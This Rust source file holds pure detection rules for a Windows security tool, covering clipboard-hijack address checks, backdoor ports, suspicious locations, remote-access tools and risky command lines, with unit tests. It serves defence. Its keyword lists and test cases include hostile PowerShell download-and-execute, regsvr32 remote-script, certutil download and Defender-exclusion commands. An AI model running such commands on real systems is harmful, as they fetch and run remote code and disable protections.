//! Pure detection rules shared by the detectors (no Windows calls here, so every rule is unit-tested).

/// Crypto address kinds a clipboard hijacker swaps.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Coin {
    Evm, // Ethereum, BSC, Polygon, Arbitrum ... (0x + 40 hex)
    Bitcoin,
    Litecoin,
    Monero,
    Tron,
    Doge,
    Ripple,
    Solana,
    Iban, // a bank account (IBAN) - clippers swap these too, not only crypto
}

impl Coin {
    pub fn name(self) -> &'static str {
        match self {
            Coin::Evm => "Ethereum / EVM",
            Coin::Bitcoin => "Bitcoin",
            Coin::Litecoin => "Litecoin",
            Coin::Monero => "Monero",
            Coin::Tron => "TRON (USDT-TRC20)",
            Coin::Doge => "Dogecoin",
            Coin::Ripple => "XRP",
            Coin::Solana => "Solana",
            Coin::Iban => "bank account (IBAN)",
        }
    }
}

/// A valid IBAN (bank account number): two country letters, two check digits, then alphanumerics,
/// total length 15-34, passing the ISO 13616 mod-97 checksum. Spaces (as banks print them) are
/// ignored. The checksum keeps random text from looking like an account number.
pub fn is_iban(text: &str) -> bool {
    let s: String = text.chars().filter(|c| !c.is_whitespace()).collect();
    if !(15..=34).contains(&s.len()) {
        return false;
    }
    let b = s.as_bytes();
    if !(b[0].is_ascii_alphabetic() && b[1].is_ascii_alphabetic() && b[2].is_ascii_digit() && b[3].is_ascii_digit()) {
        return false;
    }
    if !s.bytes().all(|c| c.is_ascii_alphanumeric()) {
        return false;
    }
    // move the first four characters to the end, map A..Z -> 10..35, the whole number mod 97 must be 1
    let mut rem: u32 = 0;
    for c in s[4..].bytes().chain(s[..4].bytes()) {
        let v = if c.is_ascii_digit() { (c - b'0') as u32 } else { (c.to_ascii_uppercase() - b'A') as u32 + 10 };
        rem = if v >= 10 { (rem * 100 + v) % 97 } else { (rem * 10 + v) % 97 };
    }
    rem == 1
}

const B58: &str = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz";
const BECH32: &str = "qpzry9x8gf2tvdw0s3jn54khce6mua7l";

fn all_in(s: &str, set: &str) -> bool {
    !s.is_empty() && s.chars().all(|c| set.contains(c))
}

/// What kind of crypto address `text` is (the whole clipboard, trimmed), or None.
pub fn crypto_kind(text: &str) -> Option<Coin> {
    let t = text.trim();
    // a bank account first: IBANs can be shorter than a crypto address and carry spaces
    if is_iban(t) {
        return Some(Coin::Iban);
    }
    let n = t.len();
    if !(25..=110).contains(&n) || t.contains(char::is_whitespace) {
        return None;
    }
    let lower = t.to_ascii_lowercase();
    if let Some(h) = t.strip_prefix("0x").or_else(|| t.strip_prefix("0X")) {
        return (h.len() == 40 && h.chars().all(|c| c.is_ascii_hexdigit())).then_some(Coin::Evm);
    }
    // bech32 must be one case
    if t == lower || t == t.to_ascii_uppercase() {
        if let Some(r) = lower.strip_prefix("bc1") {
            return ((39..=59).contains(&n) && all_in(r, BECH32)).then_some(Coin::Bitcoin);
        }
        if let Some(r) = lower.strip_prefix("ltc1") {
            return ((39..=64).contains(&n) && all_in(r, BECH32)).then_some(Coin::Litecoin);
        }
    }
    if !all_in(t, B58) {
        return None;
    }
    let first = t.chars().next()?;
    match (first, n) {
        ('4' | '8', 95 | 106) => Some(Coin::Monero),
        ('T', 34) => Some(Coin::Tron),
        ('D', 34) => Some(Coin::Doge),
        ('1' | '3', 26..=35) => Some(Coin::Bitcoin),
        ('L' | 'M', 26..=34) => Some(Coin::Litecoin),
        ('r', 25..=35) => Some(Coin::Ripple),
        (_, 32..=44) => Some(Coin::Solana),
        _ => None,
    }
}

/// Hijackers pick a replacement that starts and ends like yours, so a quick glance misses it.
pub fn lookalike(a: &str, b: &str) -> bool {
    let (a, b) = (a.trim(), b.trim());
    a != b && a.len() > 10 && b.len() > 10 && a[..4].eq_ignore_ascii_case(&b[..4]) && a[a.len() - 3..].eq_ignore_ascii_case(&b[b.len() - 3..])
}

/// Ports that remote-access trojans / reverse shells use by default.
pub const BACKDOOR_PORTS: &[(u16, &str)] = &[
    (4444, "Metasploit / reverse-shell default"),
    (4445, "Metasploit alternate"),
    (1337, "classic backdoor port"),
    (31337, "Back Orifice / 'elite' backdoor"),
    (12345, "NetBus trojan"),
    (54321, "classic backdoor port"),
    (5555, "Android debug bridge / RAT port"),
    (6666, "IRC bot / RAT port"),
    (6667, "IRC botnet control"),
    (7777, "RAT default"),
    (1604, "DarkComet RAT"),
    (5552, "njRAT"),
    (2222, "secondary SSH / backdoor"),
    (9001, "Tor relay"),
    (9050, "Tor proxy"),
    (8888, "common RAT / web shell port"),
    (3389, "Remote Desktop"),
    (5900, "VNC remote control"),
    (5938, "TeamViewer"),
    (7070, "AnyDesk direct"),
];

pub fn backdoor_port(port: u16) -> Option<&'static str> {
    BACKDOOR_PORTS.iter().find(|p| p.0 == port).map(|p| p.1)
}

/// Why a program's location is suspicious (programs that serve the network live in Program Files / Windows).
pub fn risky_location(path: &str) -> Option<&'static str> {
    let p = path.to_ascii_lowercase().replace('/', "\\");
    let has = |s: &str| p.contains(s);
    if has("\\appdata\\local\\temp\\") || has("\\windows\\temp\\") {
        Some("runs from a TEMP folder")
    } else if has("\\downloads\\") {
        Some("runs from Downloads")
    } else if has("\\$recycle.bin\\") {
        Some("runs from the Recycle Bin")
    } else if has("\\users\\public\\") {
        Some("runs from the Public user folder")
    } else if has("\\appdata\\") {
        Some("runs from AppData (where malware hides; real services live in Program Files)")
    } else if p.starts_with("c:\\programdata\\") && !has("\\microsoft\\windows defender\\") {
        Some("runs from ProgramData")
    } else if p.starts_with("c:\\perflogs\\") || p.starts_with("c:\\intel\\") {
        Some("runs from an unusual system folder")
    } else {
        None
    }
}

/// Program installed where only admins can write (Windows, Program Files).
pub fn protected_location(path: &str) -> bool {
    let p = path.to_ascii_lowercase();
    p.starts_with("c:\\windows\\") || p.starts_with("c:\\program files\\") || p.starts_with("c:\\program files (x86)\\")
}

/// Fake system names: a real svchost / lsass etc. only ever runs from System32.
pub fn fake_system_name(path: &str) -> bool {
    let p = path.to_ascii_lowercase();
    let name = p.rsplit('\\').next().unwrap_or("");
    const SYS: &[&str] = &["svchost.exe", "lsass.exe", "csrss.exe", "winlogon.exe", "services.exe", "smss.exe", "explorer.exe", "dllhost.exe", "conhost.exe", "taskhostw.exe", "rundll32.exe", "spoolsv.exe"];
    let lookalikes = ["svch0st", "scvhost", "svchost32", "svhost", "lsas.exe", "isass", "expl0rer", "csrs.exe", "winlog0n"];
    (SYS.contains(&name) && !p.starts_with("c:\\windows\\")) || lookalikes.iter().any(|l| name.contains(l))
}

/// Remote-control programs (name of the running .exe, lower case) -> product name.
pub fn remote_tool(exe_name: &str) -> Option<&'static str> {
    let n = exe_name.to_ascii_lowercase();
    const TOOLS: &[(&str, &str)] = &[
        ("anydesk", "AnyDesk"),
        ("teamviewer", "TeamViewer"),
        ("tv_w32", "TeamViewer"),
        ("tv_x64", "TeamViewer"),
        ("rustdesk", "RustDesk"),
        ("screenconnect", "ScreenConnect (ConnectWise)"),
        ("connectwisecontrol", "ScreenConnect (ConnectWise)"),
        ("splashtop", "Splashtop"),
        ("srserver", "Splashtop"),
        ("ammyy", "Ammyy Admin"),
        ("aa_v3", "Ammyy Admin"),
        ("winvnc", "VNC server"),
        ("tvnserver", "TightVNC server"),
        ("vncserver", "RealVNC server"),
        ("uvnc", "UltraVNC"),
        ("remoting_host", "Chrome Remote Desktop"),
        ("logmein", "LogMeIn"),
        ("lmiguardian", "LogMeIn"),
        ("g2ax", "GoTo Assist"),
        ("gotoassist", "GoTo Assist"),
        ("rserver3", "Radmin server"),
        ("radmin", "Radmin"),
        ("client32.exe", "NetSupport Manager (often abused RAT)"),
        ("quickassist", "Windows Quick Assist"),
        ("supremo", "Supremo"),
        ("remotepc", "RemotePC"),
        ("dwagent", "DWService agent"),
        ("meshagent", "MeshCentral agent"),
        ("atera", "Atera agent"),
        ("ninjarmm", "NinjaOne agent"),
        ("action1", "Action1 agent"),
        ("parsec", "Parsec"),
        ("zohoassist", "Zoho Assist"),
        ("hoptodesk", "HopToDesk"),
        ("tactical", "Tactical RMM"),
        ("simplehelp", "SimpleHelp"),
        ("aeroadmin", "AeroAdmin"),
        ("litemanager", "LiteManager"),
        ("romserver", "LiteManager"),
    ];
    TOOLS.iter().find(|t| n.contains(t.0)).map(|t| t.1)
}

/// Programs an intruder runs to take control: shells, script hosts and "living off the land" tools.
pub fn attacker_tool(exe_name: &str) -> bool {
    const T: &[&str] = &[
        "cmd.exe", "powershell.exe", "pwsh.exe", "powershell_ise.exe", "wscript.exe", "cscript.exe", "mshta.exe", "rundll32.exe", "regsvr32.exe", "certutil.exe", "bitsadmin.exe", "wmic.exe", "net.exe", "net1.exe",
        "whoami.exe", "reg.exe", "schtasks.exe", "sc.exe", "curl.exe", "ftp.exe", "tar.exe", "robocopy.exe", "xcopy.exe", "vssadmin.exe", "bash.exe", "wsl.exe", "nltest.exe", "netsh.exe",
    ];
    T.contains(&exe_name.to_ascii_lowercase().as_str())
}

/// The program a command line starts ("C:\x\a.exe" -y  ->  C:\x\a.exe). Expand env vars first.
pub fn command_target(cmd: &str) -> String {
    let c = cmd.trim();
    if let Some(r) = c.strip_prefix('"') {
        return r.split('"').next().unwrap_or("").to_string();
    }
    let first = c.split_whitespace().next().unwrap_or("");
    if !first.contains('\\') {
        return first.to_string(); // bare name (regsvr32 /s ...): no path with spaces possible
    }
    let lower = c.to_ascii_lowercase();
    let mut best: Option<usize> = None;
    for ext in [".exe", ".com", ".bat", ".cmd", ".ps1", ".vbs", ".vbe", ".js", ".jse", ".hta", ".dll", ".scr", ".lnk"] {
        let mut from = 0;
        while let Some(i) = lower[from..].find(ext) {
            let end = from + i + ext.len();
            if end == c.len() || matches!(c.as_bytes()[end], b' ' | b',' | b'\t') {
                best = Some(best.map_or(end, |b| b.min(end)));
                break;
            }
            from = end;
        }
    }
    match best {
        Some(e) => c[..e].to_string(),
        None => c.split_whitespace().next().unwrap_or("").to_string(),
    }
}

/// Script hosts / "living off the land" programs whose ARGUMENTS decide if it is bad.
pub fn script_host(exe_name: &str) -> bool {
    const H: &[&str] = &["powershell.exe", "pwsh.exe", "cmd.exe", "wscript.exe", "cscript.exe", "mshta.exe", "rundll32.exe", "regsvr32.exe", "certutil.exe", "bitsadmin.exe", "msiexec.exe", "wmic.exe", "forfiles.exe", "conhost.exe"];
    H.contains(&exe_name.to_ascii_lowercase().as_str())
}

/// `w` appears in `l` as a whole word.
fn word(l: &str, w: &str) -> bool {
    let b = l.as_bytes();
    let mut from = 0;
    while let Some(i) = l[from..].find(w) {
        let s = from + i;
        let e = s + w.len();
        let ok_l = s == 0 || !b[s - 1].is_ascii_alphanumeric();
        let ok_r = e == b.len() || !b[e].is_ascii_alphanumeric();
        if ok_l && ok_r {
            return true;
        }
        from = e;
    }
    false
}

fn enc_flag(t: &str) -> bool {
    matches!(t, "-e" | "-ec" | "-en" | "-enc" | "/enc" | "-encodedcommand" | "-encoded") || (t.starts_with("-enc") && t.len() <= 16)
}

fn base64(s: &str) -> Option<Vec<u8>> {
    let mut out = vec![];
    let (mut acc, mut bits) = (0u32, 0u32);
    for c in s.trim_end_matches('=').bytes() {
        let v = match c {
            b'A'..=b'Z' => c - b'A',
            b'a'..=b'z' => c - b'a' + 26,
            b'0'..=b'9' => c - b'0' + 52,
            b'+' => 62,
            b'/' => 63,
            _ => return None,
        };
        acc = (acc << 6 | v as u32) & 0xFF_FFFF;
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push((acc >> bits) as u8);
        }
    }
    Some(out)
}

/// The real text behind an encoded PowerShell command. None = not encoded, or unreadable.
pub fn decode_encoded(cmd: &str) -> Option<String> {
    let mut it = cmd.split_whitespace();
    it.by_ref().find(|t| enc_flag(&t.to_ascii_lowercase()))?;
    let b = base64(it.next()?.trim_matches(['"', '\'']))?;
    if b.is_empty() || b.len() % 2 != 0 {
        return None;
    }
    let w: Vec<u16> = b.chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect();
    String::from_utf16(&w).ok()
}

/// What is dangerous in the TEXT of a PowerShell script (after decoding). Empty = nothing.
pub fn script_text_risk(text: &str) -> Vec<&'static str> {
    let mut r = script_risk(&format!("powershell -c {text}")).map(|x| x.1).unwrap_or_default();
    let l = text.to_ascii_lowercase();
    if l.contains("sockets.tcpclient") && l.contains("getstream") {
        r.push("opens a raw network stream (remote shell)");
    }
    r
}

/// What is dangerous in a command line (hidden / encoded / download-and-run ...). None = nothing.
/// Returns (critical?, reasons).
pub fn script_risk(cmd: &str) -> Option<(bool, Vec<&'static str>)> {
    let l = cmd.to_ascii_lowercase();
    let target = command_target(&l);
    let exe = target.rsplit(['\\', '/']).next().unwrap_or("").trim_end_matches(".exe").to_string();
    let toks: Vec<&str> = l.split_whitespace().collect();
    let has = |s: &str| l.contains(s);
    let mut r: Vec<&'static str> = vec![];
    let mut crit = false;
    match exe.as_str() {
        "powershell" | "pwsh" => {
            let enc = toks.iter().any(|t| enc_flag(t));
            let hidden = has("-w hidden") || has("-windowstyle hidden") || has("-win hidden") || has("-window hidden") || has("-w 1 ") || has("-windowstyle 1");
            let download = ["downloadstring", "downloadfile", "downloaddata", "invoke-webrequest", "net.webclient", "start-bitstransfer", "invoke-restmethod"].iter().any(|k| l.contains(*k))
                || ["iwr", "irm", "wget", "curl"].iter().any(|k| word(&l, k));
            let iex = has("invoke-expression") || word(&l, "iex");
            let b64 = has("frombase64string");
            let bypass = has("bypass");
            let amsi = has("amsiutils") || has("amsiinitfailed") || has("amsi.dll");
            let defender = has("add-mppreference") || has("set-mppreference") || has("disablerealtimemonitoring");
            if enc {
                r.push("ENCODED command (hidden from reading)")
            }
            if hidden {
                r.push("runs with a HIDDEN window")
            }
            if download {
                r.push("DOWNLOADS from the internet")
            }
            if iex {
                r.push("RUNS downloaded / built text as code (IEX)")
            }
            if b64 {
                r.push("decodes Base64 data")
            }
            if amsi {
                r.push("tries to switch off Windows' script scanner (AMSI)")
            }
            if defender {
                r.push("changes Microsoft Defender settings / exclusions")
            }
            if hidden && bypass {
                r.push("bypasses the script policy")
            }
            crit = (enc && (hidden || download)) || (download && iex) || amsi || defender || (b64 && iex);
            let report = enc || amsi || defender || (download && (iex || hidden)) || (b64 && iex) || (hidden && (download || iex || b64));
            if !report {
                return None;
            }
        }
        "mshta" => {
            if has("http") || has("javascript:") || has("vbscript:") {
                r.push("mshta runs script from a web address / inline code");
                crit = true;
            } else {
                r.push("mshta (HTML application host) started: rarely used legitimately");
            }
        }
        "wscript" | "cscript" => {
            if has(".jse") || has(".vbe") || has("//e:") {
                r.push("runs an ENCODED script");
                crit = true;
            }
            if risky_location(&l).is_some() {
                r.push("runs a script from AppData / Temp / Downloads");
            }
            if r.is_empty() {
                return None;
            }
        }
        "rundll32" => {
            if has("javascript:") {
                r.push("rundll32 runs inline JavaScript");
                crit = true;
            } else if risky_location(&l).is_some() {
                r.push("rundll32 loads a DLL from AppData / Temp / Downloads");
            } else {
                return None;
            }
        }
        "regsvr32" => {
            if has("/i:http") || has("-i:http") || has("scrobj.dll") {
                r.push("regsvr32 runs a remote script (Squiblydoo)");
                crit = true;
            } else if risky_location(&l).is_some() {
                r.push("regsvr32 registers a DLL from AppData / Temp / Downloads");
            } else {
                return None;
            }
        }
        "certutil" => {
            if has("urlcache") || has("-verifyctl") {
                r.push("certutil used to DOWNLOAD a file");
                crit = has("http");
            } else if has("-decode") {
                r.push("certutil used to DECODE a hidden payload");
            } else {
                return None;
            }
        }
        "bitsadmin" => {
            if has("/transfer") || has("/addfile") || has("/setnotifycmdline") {
                r.push("bitsadmin used to download / run a file in the background");
            } else {
                return None;
            }
        }
        "msiexec" => {
            if (has("/i") || has("-i")) && has("http") && (has("/q") || has("-q")) {
                r.push("silent install straight from a web address");
                crit = true;
            } else {
                return None;
            }
        }
        "wmic" => {
            if has("process call create") || (has("/format:") && (has("http") || has(".xsl"))) {
                r.push("wmic used to start a program / run a remote stylesheet");
            } else {
                return None;
            }
        }
        "cmd" => {
            let chains = ["powershell", "mshta", "certutil", "bitsadmin", "regsvr32"].iter().any(|k| l.contains(*k));
            if chains && (has("-enc") || has("http") || has("-w hidden")) {
                r.push("command prompt chaining into a hidden / encoded / web script");
            } else {
                return None;
            }
        }
        _ => return None,
    }
    Some((crit, r))
}

/// Why a NEW autostart entry is dangerous. Empty = nothing special (a normal app registering itself).
pub fn autostart_reasons(cmd: &str, target: &str, target_exists: bool, trusted: bool) -> (bool, Vec<String>) {
    let mut r: Vec<String> = vec![];
    let mut crit = false;
    let name = target.rsplit(['\\', '/']).next().unwrap_or(target).to_ascii_lowercase();
    let host = script_host(&name) || script_host(&format!("{name}.exe"));
    if let Some((c, why)) = script_risk(cmd) {
        crit |= c;
        r.extend(why.into_iter().map(String::from));
    } else if host && risky_location(cmd).is_some() {
        r.push(format!("{name} runs a file from AppData / Temp / Downloads"));
    }
    if fake_system_name(target) {
        r.push(format!("'{name}' pretends to be a Windows program"));
        crit = true;
    }
    if let Some(p) = risky_location(target) {
        r.push(format!("the program {p}"));
    }
    if !host && !target.is_empty() {
        if !target_exists {
            // a missing file under Windows / Program Files is an uninstalled or not-yet-installed
            // part (Windows itself makes such tasks); elsewhere it may be hidden or deleted to cover tracks
            if !protected_location(target) {
                r.push("the program file is missing / hidden".into());
            }
        } else if !trusted {
            r.push("the program is NOT SIGNED".into());
            if risky_location(target).is_some() {
                crit = true;
            }
        }
    }
    (crit, r)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn crypto_addresses_are_recognised() {
        assert_eq!(crypto_kind("0x52908400098527886E0F7030069857D2E4169EE7"), Some(Coin::Evm));
        assert_eq!(crypto_kind(" bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq "), Some(Coin::Bitcoin));
        assert_eq!(crypto_kind("1BvBMSEYstWetqTFn5Au4m4GFg7xJaNVN2"), Some(Coin::Bitcoin));
        assert_eq!(crypto_kind("3J98t1WpEZ73CNmQviecrnyiWrnqRhWNLy"), Some(Coin::Bitcoin));
        assert_eq!(crypto_kind("TNPeeaaFB7K9cmo4uQpcU32zGK8G1NYqeL"), Some(Coin::Tron));
        assert_eq!(crypto_kind("DH5yaieqoZN36fDVciNyRueRGvGLR3mr7L"), Some(Coin::Doge));
        assert_eq!(crypto_kind("7EcDhSYGxXyscszYEp35KHN8vvw3svAuLKTzXwCFLtV"), Some(Coin::Solana));
        assert_eq!(crypto_kind("ltc1qg82tu3y0l5dqyxkdxw6pmxvkw7kz8k3zk5q8n6"), Some(Coin::Litecoin));
    }

    #[test]
    fn bank_accounts_iban_are_recognised() {
        // valid IBANs, with and without the spaces banks print
        assert_eq!(crypto_kind("DE89370400440532013000"), Some(Coin::Iban));
        assert_eq!(crypto_kind("GB82 WEST 1234 5698 7654 32"), Some(Coin::Iban));
        assert_eq!(crypto_kind("FR1420041010050500013M02606"), Some(Coin::Iban));
        // a wrong checksum is not an account number
        assert_eq!(crypto_kind("DE89370400440532013001"), None);
        assert!(!is_iban("hello there friend 123"));
        assert!(!is_iban("DE8937")); // too short
    }

    #[test]
    fn ordinary_text_is_not_an_address() {
        for t in ["hello world", "https://example.com/some/long/path/x", "C:\\Users\\me\\AppData\\file.exe", "0x123", "password1234567890123456789", "", "This is a sentence with many words in it ok"] {
            assert_eq!(crypto_kind(t), None, "{t}");
        }
        // bech32 with mixed case or a bad letter
        assert_eq!(crypto_kind("bc1qAr0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq"), None);
        assert_eq!(crypto_kind("bc1qbr0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq"), None); // 'b' not bech32
    }

    #[test]
    fn lookalike_swap_is_spotted() {
        assert!(lookalike("0x52908400098527886E0F7030069857D2E4169EE7", "0x5290FFFF0985278860000030069857D2E4169EE7"));
        assert!(!lookalike("0x52908400098527886E0F7030069857D2E4169EE7", "0x1111111111111111111111111111111111111111"));
        assert!(!lookalike("same", "same"));
    }

    #[test]
    fn ports_and_locations() {
        assert!(backdoor_port(4444).is_some());
        assert!(backdoor_port(443).is_none());
        assert!(risky_location(r"C:\Users\user\AppData\Roaming\Microsoft\svchost32.exe").is_some());
        assert!(risky_location(r"C:\Users\user\Downloads\tool.exe").is_some());
        assert!(risky_location(r"C:\Program Files\Mozilla Firefox\firefox.exe").is_none());
        assert!(risky_location(r"C:\Windows\System32\svchost.exe").is_none());
        assert!(protected_location(r"C:\Windows\System32\svchost.exe"));
        assert!(!protected_location(r"C:\Users\x\AppData\a.exe"));
    }

    #[test]
    fn fake_system_programs() {
        assert!(fake_system_name(r"C:\Users\x\AppData\Roaming\Microsoft\svchost32.exe"));
        assert!(fake_system_name(r"C:\Users\x\AppData\svchost.exe"));
        assert!(!fake_system_name(r"C:\Windows\System32\svchost.exe"));
        assert!(!fake_system_name(r"C:\Program Files\App\app.exe"));
    }

    #[test]
    fn command_targets() {
        assert_eq!(command_target(r#""C:\Program Files\App\app.exe" --min"#), r"C:\Program Files\App\app.exe");
        assert_eq!(command_target(r"C:\Program Files\App\app.exe --min"), r"C:\Program Files\App\app.exe");
        assert_eq!(command_target(r"rundll32.exe C:\x\evil.dll,Run"), "rundll32.exe");
        assert_eq!(command_target(r"C:\Users\a\AppData\upd.vbs"), r"C:\Users\a\AppData\upd.vbs");
        assert_eq!(command_target(r"C:\a\b.bat run.exe"), r"C:\a\b.bat");
    }

    #[test]
    fn dangerous_command_lines() {
        let (c, r) = script_risk("powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA").unwrap();
        assert!(c && r.len() >= 2);
        assert!(script_risk("powershell -c \"IEX (New-Object Net.WebClient).DownloadString('http://x/a')\"").unwrap().0);
        assert!(script_risk("powershell -c Add-MpPreference -ExclusionPath C:\\").unwrap().0);
        assert!(script_risk(r#"mshta.exe "javascript:close()""#).unwrap().0);
        assert!(script_risk("regsvr32 /s /n /u /i:http://x/a.sct scrobj.dll").unwrap().0);
        assert!(script_risk("certutil.exe -urlcache -split -f http://x/a.exe a.exe").unwrap().0);
        assert!(script_risk(r"wscript.exe C:\Users\a\AppData\Local\Temp\x.vbs").is_some());
        assert!(script_risk(r"rundll32.exe C:\Users\a\AppData\Roaming\x.dll,Start").is_some());
        assert!(script_risk(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -w hidden -enc AAAA").unwrap().0);
    }

    #[test]
    fn encoded_commands_are_read() {
        // "whoami", UTF-16LE base64
        assert_eq!(decode_encoded("pwsh -NoProfile -EncodedCommand dwBoAG8AYQBtAGkA").as_deref(), Some("whoami"));
        assert_eq!(decode_encoded("pwsh -NoProfile -enc \"dwBoAG8AYQBtAGkA\"").as_deref(), Some("whoami"));
        assert_eq!(decode_encoded("powershell -File a.ps1"), None);
        assert_eq!(decode_encoded("powershell -enc not*base64"), None);
        assert!(script_text_risk("Get-ChildItem C:\\ | Out-Null").is_empty());
        assert!(!script_text_risk("Add-MpPreference -ExclusionPath C:\\").is_empty());
    }

    #[test]
    fn normal_command_lines_are_quiet() {
        for c in [
            "powershell.exe -NoProfile -NonInteractive -Command Get-Process",
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -ExecutionPolicy Bypass -File C:\Program Files\App\setup.ps1",
            r"rundll32.exe C:\Windows\System32\shell32.dll,Control_RunDLL",
            "cmd.exe /c dir",
            r"wscript.exe C:\Program Files\App\x.vbs",
            "certutil -hashfile a.exe SHA256",
            "notepad.exe a.txt",
            "powershell -c Get-ChildItem | Where-Object Name -like '*irmx*'",
        ] {
            assert!(script_risk(c).is_none(), "{c}");
        }
    }

    #[test]
    fn autostart_judgement() {
        assert!(autostart_reasons(r#""C:\Program Files\App\app.exe" --tray"#, r"C:\Program Files\App\app.exe", true, true).1.is_empty());
        let (c, r) = autostart_reasons(r"C:\Users\a\AppData\Roaming\svchost32.exe", r"C:\Users\a\AppData\Roaming\svchost32.exe", true, false);
        assert!(c && r.len() >= 3, "{r:?}");
        assert!(autostart_reasons("powershell.exe -w hidden -enc AAAA", "powershell.exe", true, true).0);
        assert!(!autostart_reasons(r"C:\Users\a\Gone\x.exe", r"C:\Users\a\Gone\x.exe", false, true).1.is_empty());
        assert!(autostart_reasons(r"C:\Program Files\Windows Defender Advanced Threat Protection\SenseTask.exe", r"C:\Program Files\Windows Defender Advanced Threat Protection\SenseTask.exe", false, true).1.is_empty());
        // signed app installed per-user in AppData (Discord, Teams...): only the location note, not critical
        let (c, _) = autostart_reasons(r"C:\Users\a\AppData\Local\Discord\Update.exe --processStart Discord.exe", r"C:\Users\a\AppData\Local\Discord\Update.exe", true, true);
        assert!(!c);
    }

    #[test]
    fn remote_tools_and_shells() {
        assert_eq!(remote_tool("AnyDesk.exe"), Some("AnyDesk"));
        assert_eq!(remote_tool("TeamViewer_Service.exe"), Some("TeamViewer"));
        assert_eq!(remote_tool("remoting_host.exe"), Some("Chrome Remote Desktop"));
        assert_eq!(remote_tool("notepad.exe"), None);
        assert!(attacker_tool("PowerShell.exe"));
        assert!(attacker_tool("cmd.exe"));
        assert!(!attacker_tool("notepad.exe"));
    }
}
